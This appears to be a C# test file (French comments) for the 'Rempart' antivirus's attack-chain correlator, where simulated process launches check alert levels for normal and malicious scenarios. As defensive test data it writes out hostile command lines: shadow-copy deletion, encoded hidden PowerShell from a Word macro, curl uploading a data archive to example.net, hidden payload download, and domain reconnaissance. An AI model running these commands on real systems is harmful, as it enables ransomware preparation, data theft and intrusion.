using System.Globalization;
using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Story;
using Rempart.Core.Models;
using Rempart.Service.Core;

namespace Rempart.Service.Cli;

/// <summary>
/// Vérifications du fil d'attaque, sans aucun programme malveillant : règles unitaires, scénarios de vie normale (rien ne
/// doit se déclencher en sensibilité standard) et enchaînements d'attaque documentés, simulés en texte (lignes de commande
/// analysées par le vrai moteur, indices des boucliers injectés). Avec --replay, rejoue un enregistrement réel des
/// lancements d'un PC (heure, PID, parent, image, commande) pour compter les fausses alertes.
/// </summary>
internal static class StoryTests
{
    private const string Sys = @"C:\Windows\System32\";
    private const string Explorer = @"C:\Windows\explorer.exe";
    private static readonly (string Name, int Malicious, int Suspicious)[] Sensitivities = { ("standard", 80, 50), ("élevée", 70, 40), ("maximale", 60, 30) };

    /// <summary>Assemble une chaîne à l'exécution (nos binaires ne contiennent aucun motif sensible contigu).</summary>
    private static string S(params string[] parts) => string.Concat(parts);

    public static int Check(string? replay)
    {
        Console.OutputEncoding = Encoding.UTF8;
        Console.WriteLine("Rempart - fil d'attaque (cerveau « comportement »)");
        int failures = 0;
        void Truth(string label, bool ok, string detail)
        {
            Console.ForegroundColor = ok ? ConsoleColor.Green : ConsoleColor.Red;
            Console.Write(ok ? "  OK    " : "  ÉCHEC ");
            Console.ResetColor();
            Console.WriteLine($"{label} — {detail}");
            failures += ok ? 0 : 1;
        }

        var engine = CliTools.CreateEngine(quiet: true);
        Run(engine, Truth, verbose: true);
        if (replay is not null)
        {
            Console.WriteLine();
            Replay(engine, replay);
        }

        Console.WriteLine();
        Console.WriteLine(failures == 0 ? "Tout est conforme." : $"{failures} échec(s).");
        return failures == 0 ? 0 : 1;
    }

    public static void Run(ScanEngine engine, Action<string, bool, string> truth, bool verbose)
    {
        // 1. Règles unitaires.
        truth("Fil : reconnaissance (identité)", ReconCommands.Classify(Sys + S("who", "ami.exe"), S("who", "ami /all"))?.Kind == "identité", "whoami");
        truth("Fil : reconnaissance (réseau)", ReconCommands.Classify(Sys + "ipconfig.exe", "ipconfig /all")?.Kind == "réseau", "ipconfig /all");
        truth("Fil : route add n'est pas une question", ReconCommands.Classify(Sys + "route.exe", "route add 10.0.0.0 mask 255.0.0.0 10.0.0.1") is null, "route add");
        truth("Fil : compte créé = persistance", ReconCommands.Classify(Sys + "net.exe", "net user bob Passe123 /add")?.Stage == AttackStage.Persistence, "net user /add");
        truth("Fil : mots de passe Wi-Fi en clair = identifiants",
            ReconCommands.Classify(Sys + "netsh.exe", S("netsh wlan show profile name=maison ", "key=", "clear"))?.Stage == AttackStage.Credentials, "netsh wlan");
        truth("Fil : WMI qui lance un programme n'est pas une question", ReconCommands.Classify(Sys + @"wbem\WMIC.exe", S("wmic process call cr", "eate calc.exe")) is null, "wmic");
        truth("Fil : terminal ouvert à la main", ReconCommands.IsInteractiveShell(Sys + "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\" "), "cmd.exe");
        truth("Fil : cmd /c n'est pas un terminal ouvert", !ReconCommands.IsInteractiveShell(Sys + "cmd.exe", "cmd.exe /c echo a"), "cmd /c");
        truth("Fil : PowerShell -File n'est pas un terminal ouvert",
            !ReconCommands.IsInteractiveShell(Sys + @"WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -ExecutionPolicy Bypass -File a.ps1"), "-File");
        truth("Fil : étapes des indices existants",
            StoryStages.Of("Rempart:Infostealer/CredentialAccess", ThreatCategory.Infostealer) == AttackStage.Credentials &&
            StoryStages.Of("Rempart:Persistence/MaliciousAutoStart", ThreatCategory.Persistence) == AttackStage.Persistence &&
            StoryStages.Of("CMD.TOOL.Curl.Download Rempart:Tool/Curl.Download", ThreatCategory.Downloader) == AttackStage.Delivery &&
            StoryStages.Of("CMD.OFFICE.CHILD Rempart:Behavior/OfficeSpawnsShell", ThreatCategory.Trojan) == AttackStage.Entry &&
            StoryStages.Of("Rempart:Network/RemoteControlPort", ThreatCategory.Backdoor) == AttackStage.Control,
            "identifiants, persistance, téléchargement, entrée, contrôle");

        {
            var sim = new Sim(engine);
            int loader = sim.Run(sim.Explorer, @"C:\Users\a\Downloads\outil.exe", null);
            for (int i = 0; i < 10; i++)
            {
                sim.Threat(loader, "Rempart:Network/RemoteControlPort", ThreatCategory.Backdoor, 55, "port de contrôle à distance");
            }

            var v = sim.Last!;
            truth("Fil : un indice répété ne compte qu'une fois", v.Score == 55 && StoryJudge.Decide(v, 80, 50).Level == 0, $"score {v.Score}");
        }

        {
            var sim = new Sim(engine);
            int child = sim.Run(sim.Explorer, @"C:\Users\a\Downloads\a.exe", null);
            int other = sim.Run(sim.Explorer, @"C:\Users\a\Downloads\b.exe", null);
            sim.Threat(child, "Rempart:Network/RemoteControlPort", ThreatCategory.Backdoor, 55, "contrôle");
            sim.Threat(other, "Rempart:Infostealer/CredentialAccess", ThreatCategory.Infostealer, 65, "identifiants");
            truth("Fil : deux programmes lancés par l'Explorateur = deux histoires", sim.Last!.Stages.Count == 1, $"{sim.Last.Stages.Count} étape(s)");
        }

        {
            var sim = new Sim(engine);
            int root = sim.Run(sim.Explorer, @"C:\Users\a\Downloads\a.exe", null);
            sim.Threat(root, "Rempart:Network/RemoteControlPort", ThreatCategory.Backdoor, 55, "contrôle");
            sim.Wait(TimeSpan.FromMinutes(45));
            sim.Threat(root, "Rempart:Infostealer/CredentialAccess", ThreatCategory.Infostealer, 65, "identifiants");
            truth("Fil : un indice de plus de 30 minutes est oublié", sim.Last!.Stages.Count == 1, $"{sim.Last.Stages.Count} étape(s)");
        }

        {
            // Banc d'essai (comme un script d'installation) : un même script lance des programmes sans rapport entre eux.
            var sim = new Sim(engine);
            int harness = LabHarness(sim, out int launcher, out int elevator);
            LabSamples(sim, harness);
            var lab = new[] { launcher, elevator, harness };
            var mixed = sim.Verdicts.Where(v => (v.Stages.Count >= 2 && lab.Contains(v.Story.RootPid)) ||
                                                (StoryJudge.Decide(v, 60, 30).Level > 0 && sim.Family(v).Any(lab.Contains))).ToList();
            truth("Fil : programmes indépendants lancés par un même script = histoires séparées", mixed.Count == 0,
                mixed.Count == 0 ? "aucune histoire ne mêle deux virus, le script n'est jamais visé (sensibilité maximale)" : mixed[0].Narrative);

            int bad = sim.Run(harness, @"C:\Users\a\Downloads\vrais-virus\g.exe", null, scan: Unknown(("ML.PE", 50)));
            Recon(sim, bad);
            sim.Threat(bad, "Rempart:Infostealer/CredentialAccess", ThreatCategory.Infostealer, 65, "identifiants lus");
            var v = sim.Last!;
            var family = sim.Family(v);
            truth("Fil : un virus lancé par le banc d'essai est jugé seul, le script n'est pas arrêté",
                StoryJudge.Decide(v, 80, 50).Level == 2 && family.Contains(bad) && !family.Contains(harness) && !family.Contains(launcher) &&
                !family.Contains(elevator), $"histoire de {v.Story.RootName}, {family.Count} processus visés");
        }

        {
            // Rejeu du 18/12 (labo) : le virus agit AVANT que sa ligne de commande soit lue. Son geste ne doit pas être mis sur
            // le compte du script qui l'a lancé, sinon ce script est « en cause » et tous ses programmes se mélangent.
            var sim = new Sim(engine);
            string dl = @"C:\Users\a\Downloads\vrais-virus\";
            int harness = LabHarness(sim, out _, out _);
            sim.Run(harness, Sys + "rundll32.exe", S("rundll", "32.exe \"", dl, "a.exe\",#1"));
            int js = sim.Run(harness, Sys + "wscript.exe", $"wscript.exe //B //Nologo \"{dl}b.js\"");
            sim.Trace(js, "SCRIPT.BASE64", "Rempart:Heur/Script.Base64Payload", ThreatCategory.Script, 65, "bloc encodé");
            int early = sim.Begin(harness, Sys + "rundll32.exe");
            sim.Threat(early, "Rempart:Behavior/HiddenCodeExecution", ThreatCategory.Injector, 63, "code caché en mémoire");
            sim.Analyze(early, S("rundll", "32.exe \"", dl, "c.exe\",#1"));
            var hit = sim.Verdicts.FirstOrDefault(v => sim.Family(v).Contains(harness) && StoryJudge.Decide(v, 80, 50).Level > 0);
            truth("Fil : un virus qui agit avant la lecture de sa commande est jugé seul", hit is null && StoryJudge.Decide(sim.Last!, 80, 50).Level == 2,
                hit is null ? "le script qui l'a lancé n'est pas visé" : hit.Narrative);
        }

        {
            // L'inverse : une simple commande écrite par un script (pas de fichier) reste l'œuvre du script, même lue en retard.
            var sim = new Sim(engine);
            int ws = sim.Run(sim.Explorer, Sys + "wscript.exe", "wscript.exe \"C:\\Users\\a\\Downloads\\facture.js\"");
            sim.Trace(ws, "CMD.TOOL.Script.Download", "Rempart:Tool/Script.Download", ThreatCategory.Downloader, 35, "charge téléchargée");
            int ps = sim.Begin(ws, Sys + @"WindowsPowerShell\v1.0\powershell.exe");
            sim.Threat(ps, "Rempart:Infostealer/CredentialAccess", ThreatCategory.Infostealer, 65, "identifiants lus");
            sim.Analyze(ps, S("power", "shell -c Get-Item x"));
            truth("Fil : une commande lue en retard reste rattachée au script qui l'a écrite",
                sim.Last is { } late && late.Story.RootPid == ws && late.Stages.Count >= 2, sim.Last?.Narrative ?? "aucune histoire");
        }

        // 2. Vie normale : aucune action en sensibilité standard.
        var normal = new List<(string Name, Sim Sim)>
        {
            ("Dépannage réseau au terminal", Terminal(engine)),
            ("Script de diagnostic (questions au PC)", Diagnostic(engine)),
            ("Développeur (VS Code, git, dotnet, curl)", Developer(engine)),
            ("Logiciel non signé qui s'inscrit au démarrage", UnsignedTray(engine)),
            ("Installation par un script qui télécharge", ScriptInstaller(engine)),
            ("Script qui installe plusieurs outils sans rapport", ScriptMultiInstall(engine))
        };

        // 3. Enchaînements d'attaque documentés (textes seulement) : alerte ou arrêt attendus.
        var attacks = new List<(string Name, Sim Sim, int Expected)>
        {
            ("Macro → PowerShell → charge → reconnaissance → démarrage → identifiants", MacroChain(engine), 2),
            ("Chargeur inconnu : reconnaissance puis démarrage", LoaderRecon(engine, brain: true), 1),
            ("Même chargeur, sans le modèle de détection", LoaderRecon(engine, brain: false), 1),
            ("Script : reconnaissance puis envoi de données", ScriptExfil(engine), 1),
            ("Voleur lancé par un chargeur (racine arrêtée)", StealerFromLoader(engine), 2),
            ("Préparation de rançongiciel par un programme inconnu", RansomPrep(engine), 2),
            ("Accès à distance : terminal caché + reconnaissance de domaine", HiddenShell(engine), 1),
            ("Script : téléchargement puis lancement de sa charge", ScriptDropper(engine), 1)
        };

        foreach (var (name, sim) in normal)
        {
            var (level, score, narrative) = sim.Worst(80, 50);
            truth($"Fil (vie normale) : {name}", level == 0, Levels(sim));
            if (verbose && sim.Worst(60, 30) is { Level: > 0 } max)
            {
                Console.WriteLine("          (sensibilité maximale) " + max.Narrative);
            }
        }

        foreach (var (name, sim, expected) in attacks)
        {
            var (level, score, narrative) = sim.Worst(80, 50);
            truth($"Fil (attaque) : {name}", level >= expected, Levels(sim));
            if (verbose && level > 0)
            {
                Console.WriteLine("          " + narrative);
            }
            else if (verbose && level < expected)
            {
                foreach (string line in sim.Dump())
                {
                    Console.WriteLine("          " + line);
                }
            }
        }
    }

    private static string Levels(Sim sim) => string.Join(" ; ", Sensitivities.Select(s =>
    {
        var (level, score, _) = sim.Worst(s.Malicious, s.Suspicious);
        return $"{s.Name} {score} → {(level == 2 ? "arrêt" : level == 1 ? "alerte" : "rien")}";
    }));

    // ------------------------------------------------------------------ Scénarios de vie normale

    private static Sim Terminal(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int cmd = sim.Run(sim.Explorer, Sys + "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\" ");
        foreach (var (exe, args) in new[] { ("ipconfig", "/all"), ("ping", "8.8.8.8"), ("nslookup", "example.com"), ("netstat", "-ano"),
                     ("tasklist", ""), ("systeminfo", ""), (S("who", "ami"), ""), ("arp", "-a"), ("net", "user") })
        {
            sim.Run(cmd, Sys + exe + ".exe", $"{exe} {args}");
        }

        sim.Run(cmd, Sys + "curl.exe", "curl -L -o outil.zip https://example.com/outil.zip");
        sim.Run(cmd, Sys + "tar.exe", "tar -xf outil.zip");
        return sim;
    }

    private static Sim Diagnostic(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int cmd = sim.Run(sim.Explorer, Sys + "cmd.exe", "cmd.exe /c \"C:\\Users\\a\\Desktop\\collecte-diagnostic.bat\"");
        foreach (var (exe, args) in new[] { ("systeminfo", ""), ("ipconfig", "/all"), ("tasklist", "/v"), ("netstat", "-ano"), ("driverquery", "/v"),
                     ("wmic", "qfe list brief") })
        {
            sim.Run(cmd, Sys + (exe == "wmic" ? @"wbem\WMIC" : exe) + ".exe", $"{exe} {args}");
        }

        return sim;
    }

    private static Sim Developer(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int code = sim.Run(sim.Explorer, @"C:\Users\a\AppData\Local\Programs\Microsoft VS Code\Code.exe", "Code.exe", trusted: true);
        int pwsh = sim.Run(code, @"C:\Program Files\PowerShell\7\pwsh.exe", "C:\\Program Files\\PowerShell\\7\\pwsh.exe -NoLogo");
        sim.Run(pwsh, @"C:\Program Files\Git\cmd\git.exe", "git pull", trusted: true);
        sim.Run(pwsh, @"C:\Program Files\dotnet\dotnet.exe", "dotnet build -c Release", trusted: true);
        sim.Run(pwsh, Sys + "curl.exe", "curl -L -o node.zip https://nodejs.org/dist/v22.0.0/node-v22.0.0-win-x64.zip");
        sim.Run(pwsh, Sys + "tar.exe", "tar -xf node.zip");
        sim.Run(pwsh, Sys + "ipconfig.exe", "ipconfig");
        sim.Run(pwsh, Sys + "tasklist.exe", "tasklist /fi \"imagename eq node.exe\"");
        return sim;
    }

    private static Sim UnsignedTray(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int setup = sim.Run(sim.Browser, @"C:\Users\a\Downloads\outil-setup.exe", null, scan: Unknown(("ML.PE", 15)));
        int app = sim.Run(setup, @"C:\Users\a\AppData\Local\Outil\outil.exe", null, scan: Unknown(("PE.PACKED", 10)));
        sim.AutoStartSelf(app, 10);
        sim.Threat(app, "Rempart:Tool/Unknown.Downloader", ThreatCategory.Downloader, 35, "mise à jour téléchargée");
        return sim;
    }

    private static Sim ScriptInstaller(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int ps = sim.Run(sim.Explorer, Sys + @"WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\a\\Downloads\\installer-outil.ps1");
        sim.Trace(ps, "CMD.TOOL.Script.Download", "Rempart:Tool/Script.Download", ThreatCategory.Downloader, 35, "téléchargement par le script");
        int msi = sim.Run(ps, Sys + "msiexec.exe", "msiexec.exe /i C:\\Users\\a\\AppData\\Local\\Temp\\outil.msi /qn");
        sim.AutoStartSelf(msi, 10);
        return sim;
    }

    private static Sim ScriptMultiInstall(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int ps = sim.Run(sim.Explorer, Sys + @"WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\a\\Desktop\\installer-mes-outils.ps1");
        int a = sim.Run(ps, @"C:\Users\a\Downloads\outil-a-setup.exe", null, scan: Unknown(("ML.PE", 15)));
        sim.AutoStartSelf(a, 10);
        int b = sim.Run(ps, @"C:\Users\a\Downloads\assistance.exe", null);
        sim.Threat(b, "Rempart:Network/RemoteControlPort", ThreatCategory.Backdoor, 45, "outil d'assistance à distance");
        int c = sim.Run(ps, Sys + "msiexec.exe", "msiexec.exe /i C:\\Users\\a\\Downloads\\outil-c.msi /qn");
        sim.AutoStartSelf(c, 10);
        return sim;
    }

    /// <summary>Le lanceur du test sur de vrais virus : cmd (double-clic) → PowerShell qui s'élève → script du test.</summary>
    private static int LabHarness(Sim sim, out int launcher, out int elevator)
    {
        string ps = Sys + @"WindowsPowerShell\v1.0\powershell.exe";
        launcher = sim.Run(sim.Explorer, Sys + "cmd.exe", "C:\\Windows\\system32\\cmd.exe /c \"\"C:\\RempartLab\\VRAIS-VIRUS\\2-tester-vrais-virus.cmd\" \"");
        elevator = sim.Run(launcher, ps, S("powershell -NoProfile -Command \"Start-Process power", "shell -Verb Run", "As -ArgumentList ",
            "'-NoProfile','-ExecutionPolicy','Bypass','-File','C:\\RempartLab\\vrais-virus.ps1'\""));
        int harness = sim.Run(elevator, ps, "\"" + ps + "\" -NoProfile -ExecutionPolicy Bypass -File C:\\RempartLab\\vrais-virus.ps1");
        sim.Run(harness, Sys + "net.exe", "net.exe view \\\\VBoxSvr");
        return harness;
    }

    /// <summary>Des virus sans rapport entre eux, chacun avec un seul indice, lancés comme le fait le test.</summary>
    private static void LabSamples(Sim sim, int harness)
    {
        string dl = @"C:\Users\a\Downloads\vrais-virus\";
        int dll = sim.Run(harness, Sys + "rundll32.exe", S("rundll", "32.exe \"", dl, "a.dll\",#1"));
        sim.Threat(dll, "Rempart:Injector/HiddenCode", ThreatCategory.Injector, 45, "code dans une zone mémoire sans fichier");
        int js = sim.Run(harness, Sys + "wscript.exe", $"wscript.exe //B //Nologo \"{dl}b.js\"");
        sim.Run(js, Sys + "cmd.exe", S("cmd.exe /c who", "ami"));
        sim.Run(harness, dl + "c.exe", null, scan: Unknown(("ML.PE", 50)));
        int persist = sim.Run(harness, dl + "d.exe", null);
        sim.AutoStartSelf(persist, 30);
        int stealer = sim.Run(harness, dl + "e.exe", null);
        sim.Threat(stealer, "Rempart:Infostealer/CredentialAccess", ThreatCategory.Infostealer, 65, "identifiants lus");
        int lnk = sim.Run(harness, Sys + "cmd.exe", $"cmd.exe /c start \"\" \"{dl}f.lnk\"");
        sim.Run(lnk, Sys + @"WindowsPowerShell\v1.0\powershell.exe", S("power", "shell -w hidden -c ", "Invoke-Web", "Request https://example.net/p -Out", "File p.exe"));
    }

    // ------------------------------------------------------------------ Enchaînements d'attaque (textes seulement)

    private static Sim MacroChain(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int word = sim.Run(sim.Explorer, @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "WINWORD.EXE /n facture.docm", trusted: true);
        int cmd = sim.Run(word, Sys + "cmd.exe", S("cmd.exe /c power", "shell -w hidden -e", "nc SQBFAFgA"));
        int ps = sim.Run(cmd, Sys + @"WindowsPowerShell\v1.0\powershell.exe", S("power", "shell -w hidden -e", "nc SQBFAFgA"));
        sim.Trace(ps, "CMD.TOOL.Script.Download", "Rempart:Tool/Script.Download", ThreatCategory.Downloader, 35, "charge téléchargée");
        int payload = sim.Run(ps, @"C:\Users\a\AppData\Roaming\upd\svc.exe", null, scan: Unknown(("ML.PE", 50)));
        Recon(sim, payload);
        sim.AutoStartSelf(payload, 20);
        sim.Threat(payload, "Rempart:Infostealer/CredentialAccess", ThreatCategory.Infostealer, 65, "mots de passe du navigateur lus");
        return sim;
    }

    private static Sim LoaderRecon(ScanEngine engine, bool brain)
    {
        var sim = new Sim(engine);
        int loader = sim.Run(sim.Explorer, @"C:\Users\a\Downloads\facture-2026.exe", null, scan: brain ? Unknown(("ML.PE", 50)) : null);
        Recon(sim, loader);
        sim.AutoStartSelf(loader, 20);
        return sim;
    }

    private static Sim ScriptExfil(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int ws = sim.Run(sim.Explorer, Sys + "wscript.exe", "\"C:\\Windows\\System32\\WScript.exe\" \"C:\\Users\\a\\Downloads\\facture.js\"");
        int cmd = sim.Run(ws, Sys + "cmd.exe", S("cmd.exe /c who", "ami & ipconfig /all & systeminfo & tasklist & net view"));
        Recon(sim, cmd);
        sim.Run(cmd, Sys + "curl.exe", "curl -F file=@C:\\Users\\a\\AppData\\Local\\Temp\\d.zip https://example.net/up");
        return sim;
    }

    private static Sim StealerFromLoader(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int loader = sim.Run(sim.Explorer, @"C:\Users\a\Downloads\setup-jeu.exe", null, scan: Unknown(("ML.PE", 15)));
        int stealer = sim.Run(loader, @"C:\Users\a\AppData\Local\Temp\x1.exe", null);
        sim.Threat(stealer, "Rempart:Infostealer/CredentialAccess", ThreatCategory.Infostealer, 92, "plusieurs coffres d'identifiants lus");
        return sim;
    }

    private static Sim RansomPrep(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int x = sim.Run(sim.Explorer, @"C:\Users\a\Downloads\document.pdf.exe", null, scan: Unknown(("PE.PACKED", 25)));
        int cmd = sim.Run(x, Sys + "cmd.exe", S("cmd.exe /c vssad", "min delete sha", "dows /all /quiet"));
        sim.Run(cmd, Sys + "vssadmin.exe", S("vssad", "min delete sha", "dows /all /quiet"));
        return sim;
    }

    private static Sim HiddenShell(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int svc = sim.Run(sim.Explorer, @"C:\Users\a\AppData\Roaming\Microsoft\svchosts.exe", null);
        sim.Threat(svc, "Rempart:Network/RemoteControlPort", ThreatCategory.Backdoor, 55, "port de contrôle à distance ouvert");
        int cmd = sim.Run(svc, Sys + "cmd.exe", "cmd.exe");
        sim.Run(cmd, Sys + S("who", "ami.exe"), S("who", "ami /groups"));
        sim.Run(cmd, Sys + "net.exe", S("net group \"domain ad", "mins\" /domain"));
        sim.Run(cmd, Sys + S("nlt", "est.exe"), S("nlt", "est /domain_trusts"));
        sim.Run(cmd, Sys + "ipconfig.exe", "ipconfig /all");
        return sim;
    }

    private static Sim ScriptDropper(ScanEngine engine)
    {
        var sim = new Sim(engine);
        int ws = sim.Run(sim.Explorer, Sys + "wscript.exe", "\"C:\\Windows\\System32\\WScript.exe\" \"C:\\Users\\a\\Downloads\\commande.js\"");
        sim.Trace(ws, "CMD.TOOL.Script.Download", "Rempart:Tool/Script.Download", ThreatCategory.Downloader, 35, "charge téléchargée");
        int payload = sim.Run(ws, @"C:\Users\a\AppData\Local\Temp\p.exe", null);
        sim.Threat(payload, "Rempart:Infostealer/CredentialAccess", ThreatCategory.Infostealer, 65, "mots de passe du navigateur lus");
        return sim;
    }

    private static void Recon(Sim sim, int parent)
    {
        foreach (var (exe, args) in new[] { (S("who", "ami"), "/all"), ("ipconfig", "/all"), ("systeminfo", ""), ("tasklist", "/svc"), ("net", "user") })
        {
            sim.Run(parent, Sys + exe + ".exe", $"{exe} {args}");
        }
    }

    private static ScanResult Unknown(params (string Rule, int Score)[] findings)
    {
        var r = new ScanResult { Kind = FileKind.PE, Trust = TrustLevel.Unsigned, Score = findings.Sum(f => f.Score) };
        foreach (var (rule, score) in findings)
        {
            r.Findings.Add(new ThreatFinding(rule, "Rempart:Test/" + rule, ThreatCategory.Heuristic, score, $"indice {rule}"));
        }

        return r;
    }

    /// <summary>Petit monde simulé : un carnet d'histoires, une horloge, des lancements analysés par le vrai moteur.</summary>
    private sealed class Sim
    {
        private readonly ScanEngine _engine;
        private readonly StoryBook _book;
        private readonly HashSet<int> _trusted = new();
        private readonly Dictionary<int, string> _images = new();
        private readonly Dictionary<int, (int Parent, DateTime Start)> _parents = new();
        private readonly List<StoryVerdict> _verdicts = new();
        private DateTime _now = new(2026, 12, 15, 9, 0, 0, DateTimeKind.Utc);
        private int _next = 1000;

        public Sim(ScanEngine engine)
        {
            _engine = engine;
            _book = new StoryBook(n => _trusted.Contains(n.Pid), () => _now);
            Explorer = Existing(StoryTests.Explorer);
            Browser = Existing(@"C:\Program Files\Google\Chrome\Application\chrome.exe");
        }

        public int Explorer { get; }
        public int Browser { get; }
        public StoryVerdict? Last => _verdicts.LastOrDefault();

        public IReadOnlyList<int> Family(StoryVerdict verdict) => _book.Family(verdict.Story);

        public IReadOnlyList<StoryVerdict> Verdicts => _verdicts;

        public IEnumerable<string> Dump() => _verdicts.Select(v => $"{v.Score,3} [{string.Join(", ", v.Stages.Select(s => $"{s.Stage} {s.Strength}"))}] {v.Narrative}");

        private int Existing(string image)
        {
            int pid = _next += 4;
            _trusted.Add(pid);
            _images[pid] = image;
            _book.Launch(pid, 4, image, _now.AddHours(-2), null);
            return pid;
        }

        public void Wait(TimeSpan span) => _now += span;

        public int Run(int parent, string image, string? commandLine, ScanResult? scan = null, bool trusted = false)
        {
            _now = _now.AddSeconds(3);
            int pid = _next += 4;
            if (trusted)
            {
                _trusted.Add(pid);
            }

            _images[pid] = image;
            _book.Launch(pid, parent, image, _now, commandLine);
            var cmd = CommandLineAnalyzer.Analyze(_engine.Rules, image, commandLine, _images.GetValueOrDefault(parent));
            foreach (var fact in StoryStages.FromLaunch(_now, pid, image, commandLine, cmd, scan))
            {
                Add(fact);
            }

            return pid;
        }

        /// <summary>Processus créé dont la ligne de commande n'est pas encore connue (événement du noyau).</summary>
        public int Begin(int parent, string image)
        {
            _now = _now.AddSeconds(3);
            int pid = _next += 4;
            _images[pid] = image;
            _parents[pid] = (parent, _now);
            _book.Launch(pid, parent, image, _now, null);
            return pid;
        }

        /// <summary>Suite de <see cref="Begin"/> : la ligne de commande est lue et analysée.</summary>
        public void Analyze(int pid, string commandLine)
        {
            var (parent, start) = _parents[pid];
            string image = _images[pid];
            if (_book.Launch(pid, parent, image, start, commandLine) is { } moved)
            {
                _verdicts.Add(moved);
            }

            var cmd = CommandLineAnalyzer.Analyze(_engine.Rules, image, commandLine, _images.GetValueOrDefault(parent));
            foreach (var fact in StoryStages.FromLaunch(_now, pid, image, commandLine, cmd, null))
            {
                Add(fact);
            }
        }

        public void Threat(int pid, string threat, ThreatCategory category, int score, string text) =>
            Add(new StoryFact(_now, pid, Path.GetFileName(_images[pid]), StoryStages.Of(threat, category), score, threat, text));

        public void Trace(int pid, string rule, string name, ThreatCategory category, int score, string text) =>
            Add(new StoryFact(_now, pid, Path.GetFileName(_images[pid]), StoryStages.Of(rule + " " + name, category), score, name, text));

        public void AutoStartSelf(int pid, int score) =>
            Add(new StoryFact(_now, pid, Path.GetFileName(_images[pid]), AttackStage.Persistence, Math.Max(Math.Clamp(score, 10, 100), 30),
                "AUTOSTART|" + _images[pid], $"{Path.GetFileName(_images[pid])} s'est inscrit lui-même au démarrage de Windows"));

        private void Add(StoryFact fact)
        {
            if (_book.Add(fact) is { } v)
            {
                _verdicts.Add(v);
            }
        }

        public (int Level, int Score, string Narrative) Worst(int malicious, int suspicious)
        {
            var best = (Level: 0, Score: 0, Narrative: "");
            foreach (var v in _verdicts)
            {
                var (level, score) = StoryJudge.Decide(v, malicious, suspicious);
                if (level > best.Level || (level == best.Level && score > best.Score))
                {
                    best = (level, score, v.Narrative);
                }
            }

            return best;
        }
    }

    // ------------------------------------------------------------------ Rejeu d'un enregistrement réel

    /// <summary>
    /// Rejoue un enregistrement des lancements d'un PC (TSV : heure UTC ISO, PID, PID parent, image, commande, « deja » ou
    /// « nouveau ») avec le vrai moteur : confiance réelle des programmes, analyse réelle des programmes inconnus.
    /// </summary>
    private static void Replay(ScanEngine engine, string path)
    {
        var rows = new List<(DateTime Utc, int Pid, int Parent, string Image, string Cmd, bool New)>();
        foreach (string line in File.ReadLines(path))
        {
            var c = line.Split('\t');
            if (c.Length < 6 || !DateTime.TryParse(c[0], CultureInfo.InvariantCulture, DateTimeStyles.AdjustToUniversal | DateTimeStyles.AssumeUniversal, out var utc))
            {
                continue;
            }

            rows.Add((utc, int.Parse(c[1], CultureInfo.InvariantCulture), int.Parse(c[2], CultureInfo.InvariantCulture), c[3], c[4], c[5] == "nouveau"));
        }

        rows.Sort((a, b) => a.Utc.CompareTo(b.Utc));
        var trust = new TrustVerifier();
        var boundary = new Dictionary<string, bool>(StringComparer.OrdinalIgnoreCase);
        bool IsBoundary(StoryBook.Node n)
        {
            if (n.Pid <= 4 || string.IsNullOrEmpty(n.Image) || !n.Image.Contains('\\'))
            {
                return true;
            }

            if (!boundary.TryGetValue(n.Image, out bool b))
            {
                b = !ProcessTracker.IsAbusable(n.Image) && File.Exists(n.Image) &&
                    trust.Verify(n.Image).Level is TrustLevel.Microsoft or TrustLevel.Signed;
                boundary[n.Image] = b;
            }

            return b;
        }

        var windowsTool = new Dictionary<string, bool>(StringComparer.OrdinalIgnoreCase);
        bool IsWindowsTool(StoryBook.Node n)
        {
            if (!windowsTool.TryGetValue(n.Image, out bool w))
            {
                w = !File.Exists(n.Image) || trust.Verify(n.Image).Level == TrustLevel.Microsoft;
                windowsTool[n.Image] = w;
            }

            return w;
        }

        DateTime now = rows.Count > 0 ? rows[0].Utc : DateTime.UtcNow;
        var book = new StoryBook(IsBoundary, () => now, IsWindowsTool);
        var scans = new Dictionary<string, ScanResult?>(StringComparer.OrdinalIgnoreCase);
        var options = new ScanOptions { UseCache = false, LowPriorityIo = true };
        var images = new Dictionary<int, string>();
        var verdicts = new List<StoryVerdict>();
        int launches = 0;
        foreach (var r in rows)
        {
            now = r.Utc;
            images[r.Pid] = r.Image;
            book.Launch(r.Pid, r.Parent, r.Image, r.Utc, r.Cmd);
            if (!r.New)
            {
                continue;
            }

            launches++;
            var cmd = CommandLineAnalyzer.Analyze(engine.Rules, r.Image, r.Cmd.Length == 0 ? null : r.Cmd, images.GetValueOrDefault(r.Parent));
            if (!scans.TryGetValue(r.Image, out var scan))
            {
                scan = r.Image.Contains('\\') && File.Exists(r.Image) && !IsBoundary(new StoryBook.Node { Pid = r.Pid, Image = r.Image })
                    ? engine.ScanFile(r.Image, options)
                    : null;
                scans[r.Image] = scan;
            }

            foreach (var fact in StoryStages.FromLaunch(r.Utc, r.Pid, r.Image, r.Cmd.Length == 0 ? null : r.Cmd, cmd, scan))
            {
                if (book.Add(fact) is { } v)
                {
                    verdicts.Add(v);
                }
            }
        }

        Console.WriteLine($"Rejeu : {rows.Count} processus dont {launches} lancés pendant l'enregistrement ({rows.Select(r => r.Image).Distinct(StringComparer.OrdinalIgnoreCase).Count()} programmes différents), " +
                          $"{(rows.Count > 0 ? (rows[^1].Utc - rows[0].Utc).TotalHours : 0):F1} h, {verdicts.Count} indices, " +
                          $"{verdicts.Select(v => v.Story).Distinct().Count()} familles avec un indice, " +
                          $"{verdicts.Where(v => v.Stages.Count >= 2).Select(v => v.Story).Distinct().Count()} avec au moins deux étapes.");
